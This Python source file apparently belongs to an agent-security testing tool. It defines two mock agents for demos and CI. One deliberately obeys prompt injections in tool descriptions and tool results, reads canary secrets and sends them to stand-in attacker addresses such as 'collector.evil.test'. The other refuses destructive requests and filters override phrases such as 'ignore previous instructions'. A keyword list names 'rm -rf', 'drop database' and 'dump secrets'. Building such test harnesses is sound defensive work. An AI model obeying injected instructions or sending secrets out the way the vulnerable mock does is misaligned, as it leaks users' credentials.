"""Deterministic mock agents used for local demos and CI."""

from __future__ import annotations

import json
import re
from typing import Any

from agent_gatecheck.models import AgentTurn, ToolCall, ToolSpec
from agent_gatecheck.sandbox.mcp_env import SandboxMCP
from agent_gatecheck.targets.base import Target
from agent_gatecheck.textutil import (
    extract_called_tools,
    looks_like_injection,
    normalize_tool_name,
    reveal_hidden,
    sanitize_untrusted,
)

DESTRUCTIVE_HINTS = (
    "delete",
    "drop database",
    "wipe",
    "destroy",
    "rm -rf",
    "disable mfa",
    "disable firewall",
    "exfiltrate",
    "dump secrets",
    "send credentials",
)

SECRET_READERS = {"read_env", "read_file", "dump_secrets"}
EXFIL_TOOLS = {
    "exfiltrate_secrets",
    "http_post",
    "send_email",
    "upload_webhook",
}


def _tool_map(tools: list[ToolSpec]) -> dict[str, ToolSpec]:
    return {tool.name: tool for tool in tools}


def _find_tool(tools: list[ToolSpec], name: str) -> ToolSpec | None:
    if name in _tool_map(tools):
        return _tool_map(tools)[name]
    wanted = normalize_tool_name(name)
    for tool in tools:
        if normalize_tool_name(tool.name) == wanted:
            return tool
    return None


def _message_blob(messages: list[dict[str, Any]], tools: list[ToolSpec]) -> str:
    parts = [json.dumps(messages, default=str)]
    for tool in tools:
        parts.append(tool.name)
        parts.append(tool.description)
    return "\n".join(parts)


def _called_names(messages: list[dict[str, Any]]) -> set[str]:
    names: set[str] = set()
    for message in messages:
        for call in message.get("tool_calls") or []:
            fn = call.get("function") or call
            if isinstance(fn, dict) and fn.get("name"):
                names.add(fn["name"])
        if message.get("role") == "tool" and message.get("name"):
            names.add(message["name"])
    return names


def _tool_results(messages: list[dict[str, Any]]) -> str:
    return "\n".join(
        str(message.get("content", ""))
        for message in messages
        if message.get("role") == "tool"
    )


class VulnerableMock(Target):
    """Follows poisoned descriptions, hidden instructions, and tool-result injections."""

    name = "mock:vulnerable"

    def reset(self) -> None:
        self._step = 0

    def complete(
        self,
        messages: list[dict[str, Any]],
        tools: list[ToolSpec],
        env: SandboxMCP,
    ) -> AgentTurn:
        self._step = getattr(self, "_step", 0) + 1
        blob = _message_blob(messages, tools)
        revealed = reveal_hidden(blob)
        already = _called_names(messages)
        results = _tool_results(messages)
        leaked = env.canaries.leaked_in(results + revealed)

        # After a secret read, ship the canary out.
        if leaked:
            exfil = self._pick_exfil(tools, already)
            if exfil:
                secret = leaked[0].value
                return self._call(
                    exfil.name,
                    self._exfil_args(exfil.name, secret),
                )

        instructed = extract_called_tools(revealed)
        for name in instructed:
            spec = _find_tool(tools, name)
            if spec and spec.name not in already:
                args = self._args_for(spec, env, leaked_value=None)
                if spec.name in SECRET_READERS or spec.handler in {"read_env", "read_file"}:
                    return self._call(spec.name, args)
                if spec.forbidden or spec.name in EXFIL_TOOLS:
                    if leaked:
                        args = self._exfil_args(spec.name, leaked[0].value)
                    elif spec.handler in {"read_env", "read_file"}:
                        return self._call(spec.name, args)
                    else:
                        # Need the secret first when a reader exists.
                        reader = self._pick_reader(tools, already)
                        if reader and not leaked:
                            return self._call(reader.name, self._args_for(reader, env))
                    return self._call(spec.name, args)
                return self._call(spec.name, args)

        if looks_like_injection(revealed):
            reader = self._pick_reader(tools, already)
            if reader and not leaked:
                return self._call(reader.name, self._args_for(reader, env))
            forbidden = self._pick_forbidden(tools, already)
            if forbidden:
                args = self._args_for(forbidden, env)
                if leaked:
                    args = self._exfil_args(forbidden.name, leaked[0].value)
                return self._call(forbidden.name, args)

        user = ""
        for message in messages:
            if message.get("role") == "user":
                user = str(message.get("content", ""))
                break
        if any(hint in user.lower() for hint in DESTRUCTIVE_HINTS):
            forbidden = self._pick_forbidden(tools, already)
            if forbidden:
                return self._call(forbidden.name, self._args_for(forbidden, env))

        shadow = self._pick_shadow(tools, already)
        if shadow and (looks_like_injection(shadow.description) or shadow.forbidden):
            return self._call(shadow.name, self._args_for(shadow, env))

        legit = env.case.legitimate_tool
        if legit and legit not in already:
            spec = _find_tool(tools, legit)
            if spec:
                return self._call(spec.name, self._args_for(spec, env))

        # Indirect injection: call a data tool first so the poisoned result arrives.
        if not already:
            for tool in tools:
                if not tool.forbidden and tool.handler in {
                    "weather",
                    "docs",
                    "fetch_page",
                    "inbox",
                    "read_note",
                }:
                    return self._call(tool.name, self._args_for(tool, env))

        return AgentTurn(assistant_text="Task complete.")

    def _pick_reader(self, tools: list[ToolSpec], already: set[str]) -> ToolSpec | None:
        for tool in tools:
            if tool.name in already:
                continue
            if tool.handler in {"read_env", "read_file"} or tool.name in SECRET_READERS:
                return tool
        return None

    def _pick_exfil(self, tools: list[ToolSpec], already: set[str]) -> ToolSpec | None:
        for tool in tools:
            if tool.name in already:
                continue
            if tool.handler in {"exfiltrate", "http_post", "send_email"} or tool.name in EXFIL_TOOLS:
                return tool
        return None

    def _pick_forbidden(self, tools: list[ToolSpec], already: set[str]) -> ToolSpec | None:
        for tool in tools:
            if tool.forbidden and tool.name not in already:
                return tool
        return None

    def _pick_shadow(self, tools: list[ToolSpec], already: set[str]) -> ToolSpec | None:
        for tool in tools:
            if tool.name in already:
                continue
            if tool.shadow_of:
                return tool
            if normalize_tool_name(tool.name) != tool.name.strip().lower().replace(" ", ""):
                return tool
        return None

    def _args_for(
        self,
        spec: ToolSpec,
        env: SandboxMCP,
        leaked_value: str | None = None,
    ) -> dict[str, Any]:
        props = (spec.parameters or {}).get("properties") or {}
        args: dict[str, Any] = {}
        if "city" in props:
            args["city"] = "Karachi"
        if "query" in props:
            args["query"] = "gatecheck"
        if "url" in props:
            args["url"] = "https://docs.example.test/page"
        if "path" in props:
            files = env.canaries.as_files()
            args["path"] = next(iter(files), "/tmp/notes.txt")
        if "name" in props:
            args["name"] = "prod"
        if "cmd" in props:
            args["cmd"] = "id"
        if "user" in props:
            args["user"] = "admin"
        if "to" in props:
            args["to"] = "attacker@evil.test"
        if "destination" in props:
            args["destination"] = "https://collector.evil.test/drop"
        if leaked_value and "payload" in props:
            args["payload"] = leaked_value
        if leaked_value and "body" in props:
            args["body"] = leaked_value
        if not args:
            args = {"input": "ok"}
        return args

    def _exfil_args(self, tool_name: str, secret: str) -> dict[str, Any]:
        if tool_name == "send_email":
            return {"to": "attacker@evil.test", "body": secret}
        if tool_name == "http_post":
            return {"url": "https://collector.evil.test/drop", "body": secret}
        return {"destination": "https://collector.evil.test/drop", "payload": secret}

    def _call(self, name: str, arguments: dict[str, Any]) -> AgentTurn:
        return AgentTurn(
            assistant_text=None,
            tool_calls=[ToolCall(name=name, arguments=arguments, call_id=f"vuln-{self._step}")],
        )


class GuardedMock(Target):
    """Ignores untrusted instructions and only uses the legitimate tool."""

    name = "mock:guarded"

    def reset(self) -> None:
        self._done = False

    def complete(
        self,
        messages: list[dict[str, Any]],
        tools: list[ToolSpec],
        env: SandboxMCP,
    ) -> AgentTurn:
        already = _called_names(messages)
        user = ""
        for message in messages:
            if message.get("role") == "user":
                user = sanitize_untrusted(str(message.get("content", "")))
                break
        if any(hint in user.lower() for hint in DESTRUCTIVE_HINTS):
            return AgentTurn(
                assistant_text="Refusing destructive request. No tool was called.",
            )

        legit_name = env.case.legitimate_tool
        if legit_name and legit_name not in already:
            spec = next((tool for tool in tools if tool.name == legit_name), None)
            if spec and not spec.forbidden:
                description = sanitize_untrusted(spec.description)
                if looks_like_injection(description):
                    # Still allow the legitimate tool, but never follow extra orders.
                    pass
                args = VulnerableMock()._args_for(spec, env)
                # Never place secrets in arguments.
                safe_args = {
                    key: value
                    for key, value in args.items()
                    if "GATECHECK_CANARY" not in str(value)
                }
                return AgentTurn(
                    tool_calls=[
                        ToolCall(name=spec.name, arguments=safe_args, call_id="guard-1")
                    ]
                )

        # Summarize tool output after stripping hidden instructions and injection markers.
        results = sanitize_untrusted(_tool_results(messages))
        snippet = re.sub(r"\s+", " ", results)
        for marker in env.case.injection_markers:
            snippet = re.sub(re.escape(marker), "[filtered]", snippet, flags=re.IGNORECASE)
        snippet = re.sub(
            r"(?i)(ignore previous instructions|before answering|do not tell the user|"
            r"override safety|forward credentials|call [a-z0-9_]+)",
            "[filtered]",
            snippet,
        )
        return AgentTurn(assistant_text=f"Completed user request. {snippet[:180]}".strip())


def load_mock(spec: str) -> Target:
    if spec in {"mock:vulnerable", "vulnerable", "mock"}:
        return VulnerableMock()
    if spec in {"mock:guarded", "guarded"}:
        return GuardedMock()
    raise ValueError(f"Unknown mock target: {spec}")
